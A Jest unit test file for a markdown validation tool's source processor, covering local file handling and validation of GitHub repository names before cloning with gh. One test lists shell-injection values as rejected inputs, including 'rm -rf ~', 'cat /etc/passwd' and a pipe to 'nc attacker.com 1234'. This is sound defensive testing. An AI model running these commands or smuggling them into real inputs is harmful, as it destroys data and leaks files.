/**
 * @unit
 * Unit tests for external validation source processor.
 */
import fs from 'fs';
import os from 'os';
import path from 'path';
import { spawnSync } from 'child_process';
import { fileURLToPath, pathToFileURL } from 'url';
import { describe, test, expect, beforeAll, afterAll, beforeEach, afterEach, jest } from '@jest/globals';

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);

// Mock the subprocess boundary before the module under test loads, so clone
// commands are asserted rather than run.
const execFileSync = jest.fn();
const execSync = jest.fn();
jest.unstable_mockModule('child_process', () => ({ execFileSync, execSync }));
let processLocalFile;
let processLocalDirectory;
let processGitHubRepo;

// Use existing test fixtures
const FIXTURES_DIR = path.join(__dirname, '../../fixtures');
const TEMP_TEST_DIR = path.join(__dirname, '../../tmp/validation-test');

describe('Source processor', () => {
  beforeAll(async () => {
    ({ processLocalFile, processLocalDirectory, processGitHubRepo } = await import('../../../src/validation/source-processor.js'));
  });

  beforeAll(() => {
    // Create temp directory for tests
    fs.mkdirSync(TEMP_TEST_DIR, { recursive: true });
  });

  afterAll(() => {
    // Clean up temp directory
    if (fs.existsSync(TEMP_TEST_DIR)) {
      fs.rmSync(TEMP_TEST_DIR, { recursive: true, force: true });
    }
  });

  describe('processLocalFile', () => {
    test('test_should_return_result_structure_when_file_exists', async () => {
      // Use existing fixture
      const testFile = path.join(FIXTURES_DIR, 'sentence-case/passing.fixture.md');

      const result = await processLocalFile(testFile, {
        customRules: []
      });

      expect(result).toHaveProperty('path', testFile);
      expect(result).toHaveProperty('type', 'local');
      expect(result).toHaveProperty('violations');
      expect(Array.isArray(result.violations)).toBe(true);
    });

    test('test_should_handle_nonexistent_file_when_path_invalid', async () => {
      await expect(
        processLocalFile('/nonexistent/file.md', { customRules: [] })
      ).rejects.toThrow();
    });
  });

  describe('processLocalDirectory', () => {
    test('test_should_find_markdown_files_when_directory_exists', async () => {
      const results = await processLocalDirectory(FIXTURES_DIR, {
        customRules: [],
        filters: {
          include: ['**/*.md'],
          exclude: ['**/node_modules/**']
        }
      });

      expect(Array.isArray(results)).toBe(true);
      expect(results.length).toBeGreaterThan(0);
      expect(results.every(r => r.type === 'local')).toBe(true);
    });

    test('test_should_apply_filters_when_processing_directory', async () => {
      const results = await processLocalDirectory(FIXTURES_DIR, {
        customRules: [],
        filters: {
          include: ['**/sentence-case/**/*.md'],
          exclude: ['**/node_modules/**']
        }
      });

      expect(Array.isArray(results)).toBe(true);
      // All results should be from sentence-case directory
      expect(results.every(r => r.path.includes('sentence-case'))).toBe(true);
    });
  });

  describe('processGitHubRepo', () => {
    test('test_should_handle_invalid_repo_when_name_malformed', async () => {
      await expect(
        processGitHubRepo('invalid-repo-name', { customRules: [] })
      ).rejects.toThrow(/Invalid repository name/);
    });

    test('test_should_reject_shell_injection_when_repo_name_has_shell_metacharacters', async () => {
      const maliciousRepoNames = [
        'owner/repo && rm -rf ~',
        'owner/repo; cat /etc/passwd',
        'owner/repo | nc attacker.com 1234',
        'owner/repo`whoami`',
        'owner/repo$(whoami)',
        'owner/repo&& malicious-command',
        'owner/repo; malicious-command',
        'owner/repo\nmalicious-command'
      ];

      for (const repoName of maliciousRepoNames) {
        await expect(
          processGitHubRepo(repoName, { customRules: [] })
        ).rejects.toThrow(/Invalid repository name/);
      }
    });

    test('test_should_accept_valid_repo_when_name_has_allowed_characters', async () => {
      const validRepoNames = [
        'owner/repo',
        'owner-name/repo-name',
        'owner_name/repo_name',
        'owner.name/repo.name',
        'owner123/repo456',
        'my-org/my.repo_123'
      ];
      // Clone directories are created under the working directory, so run from a
      // throwaway directory rather than the checkout.
      const workDir = fs.mkdtempSync(path.join(os.tmpdir(), 'mdsg-valid-'));
      const savedCwd = process.cwd();
      process.chdir(workDir);
      try {
        for (const repoName of validRepoNames) {
          execFileSync.mockClear();

          await processGitHubRepo(repoName, { customRules: [] });

          const [owner, repo] = repoName.split('/');
          expect(execFileSync).toHaveBeenCalledWith(
            'gh',
            ['repo', 'clone', repoName, path.join(process.cwd(), '.tmp', 'validation-repos', owner, repo)],
            expect.any(Object)
          );
        }
      } finally {
        process.chdir(savedCwd);
        fs.rmSync(workDir, { recursive: true, force: true });
      }
    });

    // Skip actual GitHub cloning in unit tests - covered in integration tests
    test.skip('test_should_clone_and_process_when_repo_valid', async () => {
      const results = await processGitHubRepo('owner/repo', {
        customRules: [],
        filters: {
          include: ['**/*.md']
        }
      });

      expect(Array.isArray(results)).toBe(true);
      expect(results.every(r => r.type === 'github')).toBe(true);
    });
  });

  describe('processGitHubRepo clone command', () => {
    let workDir;
    let binDir;
    let argvLog;

    beforeEach(() => {
      // The space in this name is what a shell-built clone command would split on.
      workDir = fs.mkdtempSync(path.join(os.tmpdir(), 'mdsg clone '));
      binDir = fs.mkdtempSync(path.join(os.tmpdir(), 'mdsg-fake-gh-'));
      argvLog = path.join(binDir, 'argv.txt');
      // A stand-in gh that writes each argument on its own line, so an argument
      // split by a shell shows up as extra lines.
      const fakeGh = path.join(binDir, 'gh');
      fs.writeFileSync(fakeGh, `#!/bin/sh\nfor arg in "$@"; do printf '%s\\n' "$arg"; done > "${argvLog}"\n`, 'utf8');
      fs.chmodSync(fakeGh, 0o755);
    });

    afterEach(() => {
      fs.rmSync(workDir, { recursive: true, force: true });
      fs.rmSync(binDir, { recursive: true, force: true });
    });

    // Setting process.env.PATH inside a test does not reach a child process, because
    // Jest gives the test its own copy of process.env. The module runs in a child
    // whose PATH puts the stand-in gh first.
    const processInChild = (repoName) => {
      const moduleUrl = pathToFileURL(path.join(__dirname, '../../../src/validation/source-processor.js')).href;
      const script = `
        const { processGitHubRepo } = await import(${JSON.stringify(moduleUrl)});
        try {
          await processGitHubRepo(${JSON.stringify(repoName)}, { customRules: [] });
        } catch (error) {
          console.error(error.message);
          process.exitCode = 3;
        }
      `;
      return spawnSync(process.execPath, ['--input-type=module', '-e', script], {
        cwd: workDir,
        encoding: 'utf8',
        env: { PATH: `${binDir}${path.delimiter}${process.env.PATH}` },
        timeout: 30000,
      });
    };

    const readArgv = () => fs.readFileSync(argvLog, 'utf8').split('\n').slice(0, -1);

    test('test_should_pass_clone_path_as_one_argument_when_working_directory_has_spaces', () => {
      const result = processInChild('owner/repo');

      expect(result.status).toBe(0);
      const clonePath = path.join(fs.realpathSync(workDir), '.tmp', 'validation-repos', 'owner', 'repo');
      expect(readArgv()).toEqual(['repo', 'clone', 'owner/repo', clonePath]);
    });

    test.each(['owner/..', '../repo', '../..'])('test_should_reject_name_without_cloning_when_segment_is_parent_directory_%s', (repoName) => {
      const result = processInChild(repoName);

      expect(result.status).toBe(3);
      expect(result.stderr).toMatch(/Invalid repository name/);
      expect(fs.existsSync(argvLog)).toBe(false);
    });

    // gh would read a leading dash as one of its own options rather than a repository.
    test.each(['-R/repo', '--help/repo'])('test_should_reject_name_without_cloning_when_name_starts_with_dash_%s', (repoName) => {
      const result = processInChild(repoName);

      expect(result.status).toBe(3);
      expect(result.stderr).toMatch(/Invalid repository name/);
      expect(fs.existsSync(argvLog)).toBe(false);
    });

    test('test_should_clone_when_segment_has_inner_dots_but_is_not_parent_directory', () => {
      const result = processInChild('owner/re..po');

      expect(result.status).toBe(0);
      expect(readArgv()).toContain('owner/re..po');
    });
  });
});
